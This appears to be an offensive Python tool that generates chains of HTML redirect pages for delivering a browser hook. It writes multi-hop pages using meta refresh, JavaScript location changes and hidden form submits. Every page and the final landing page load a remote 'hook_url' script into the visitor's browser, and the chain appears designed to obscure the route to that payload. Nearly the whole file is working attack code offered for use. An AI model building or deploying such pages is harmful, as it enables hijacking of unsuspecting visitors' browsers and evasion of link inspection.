import asyncio
import hashlib
import json
import os
import sys
from html import escape
from urllib.parse import urlparse


REDIRECT_TECHNIQUES = [
    "meta_refresh",
    "js_replace",
    "js_timeout",
    "form_submit",
]


def _ensure_url(value: str) -> str:
    parsed = urlparse(value)
    if parsed.scheme:
        return value
    return f"https://{value}"


def _js_safe(url: str) -> str:
    return json.dumps(url)[1:-1]


def _hook_tag(hook_url: str) -> str:
    safe = escape(hook_url, quote=True)
    return f'<script src="{safe}"></script>'


def _meta_refresh_page(next_url: str, hook_url: str) -> str:
    safe = escape(next_url, quote=True)
    return (
        "<!DOCTYPE html><html><head>"
        f'<meta http-equiv="refresh" content="2;url={safe}">'
        f"<title>Redirecting</title></head><body>"
        f"<p>Redirecting&hellip;</p>"
        f"{_hook_tag(hook_url)}"
        f"</body></html>"
    )


def _js_replace_page(next_url: str, hook_url: str) -> str:
    js_next = _js_safe(next_url)
    return (
        "<!DOCTYPE html><html><head><title>Loading</title></head><body>"
        f"<p>Loading&hellip;</p>"
        f"{_hook_tag(hook_url)}"
        f'<script>setTimeout(function(){{window.location.replace("{js_next}")}},2000)</script>'
        f"</body></html>"
    )


def _js_timeout_page(next_url: str, hook_url: str) -> str:
    js_next = _js_safe(next_url)
    return (
        "<!DOCTYPE html><html><head><title>Loading</title></head><body>"
        f"<p>Loading&hellip;</p>"
        f"{_hook_tag(hook_url)}"
        f'<script>setTimeout(function(){{location.href="{js_next}"}},2000)</script>'
        f"</body></html>"
    )


def _form_submit_page(next_url: str, hook_url: str) -> str:
    safe = escape(next_url, quote=True)
    return (
        "<!DOCTYPE html><html><head><title>Redirecting</title></head><body>"
        f"<p>Redirecting&hellip;</p>"
        f"{_hook_tag(hook_url)}"
        f'<form id="f" method="GET" action="{safe}" style="display:none">'
        f'<input type="submit"></form>'
        f"<script>setTimeout(function(){{document.getElementById('f').submit()}},2000)</script>"
        f"</body></html>"
    )


def _landing_page(hook_url: str) -> str:
    safe = escape(hook_url, quote=True)
    return (
        "<!DOCTYPE html><html><head><title>Welcome</title></head><body>"
        f'<script src="{safe}"></script>'
        f"</body></html>"
    )


GENERATORS = {
    "meta_refresh": _meta_refresh_page,
    "js_replace": _js_replace_page,
    "js_timeout": _js_timeout_page,
    "form_submit": _form_submit_page,
}


class RedirectChainBuilder:

    def __init__(self):
        pass

    def _technique_for_hop(self, index: int) -> str:
        return REDIRECT_TECHNIQUES[index % len(REDIRECT_TECHNIQUES)]

    def _generate_redirect(self, next_url: str, hook_url: str, technique: str) -> str:
        return GENERATORS[technique](next_url, hook_url)

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        hops = options.get("hops", 3)
        domains: list[str] | None = options.get("domains")
        filename = options.get("filename", "redirect_0.html")

        os.makedirs(output_dir, exist_ok=True)

        chain: list[str] = []
        total_size = 0

        if domains:
            domains = [_ensure_url(d) for d in domains]
            targets = list(domains) + [hook_url]

            entry_html = self._generate_redirect(
                targets[0], hook_url, self._technique_for_hop(0)
            )
            entry_path = os.path.join(output_dir, filename)
            with open(entry_path, "w", encoding="utf-8") as f:
                f.write(entry_html)
            chain.append(filename)
            total_size += len(entry_html)

            for url in targets[:-1]:
                chain.append(url)

            landing_name = "landing.html"
            landing_html = _landing_page(hook_url)
            landing_path = os.path.join(output_dir, landing_name)
            with open(landing_path, "w", encoding="utf-8") as f:
                f.write(landing_html)
            chain.append(landing_name)
            total_size += len(landing_html)

        else:
            landing_name = f"redirect_{hops}.html"
            landing_html = _landing_page(hook_url)
            landing_path = os.path.join(output_dir, landing_name)
            with open(landing_path, "w", encoding="utf-8") as f:
                f.write(landing_html)
            total_size += len(landing_html)

            for i in reversed(range(hops)):
                next_file = f"redirect_{i + 1}.html"
                current_file = f"redirect_{i}.html"
                technique = self._technique_for_hop(i)
                html = self._generate_redirect(next_file, hook_url, technique)
                path = os.path.join(output_dir, current_file)
                with open(path, "w", encoding="utf-8") as f:
                    f.write(html)
                total_size += len(html)

            chain = [f"redirect_{i}.html" for i in range(hops + 1)]

        entry_path = os.path.join(output_dir, filename)
        with open(entry_path, "r", encoding="utf-8") as f:
            entry_content = f.read()

        return {
            "output": entry_path,
            "hook_url": hook_url,
            "hops": hops,
            "chain": chain,
            "size": total_size,
            "hash": hashlib.sha256(entry_content.encode()).hexdigest()[:16],
        }


async def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [hops]")
        sys.exit(1)

    hook_url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else "./redirect_output"
    hops = int(sys.argv[3]) if len(sys.argv) > 3 else 3

    builder = RedirectChainBuilder()
    result = await builder.build(hook_url, output_dir, {"hops": hops})
    print(f"[+] Redirect chain generated: {result['output']}")
    print(f"    Hops: {result['hops']}")
    print(f"    Chain: {' -> '.join(result['chain'])}")
    print(f"    Total size: {result['size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
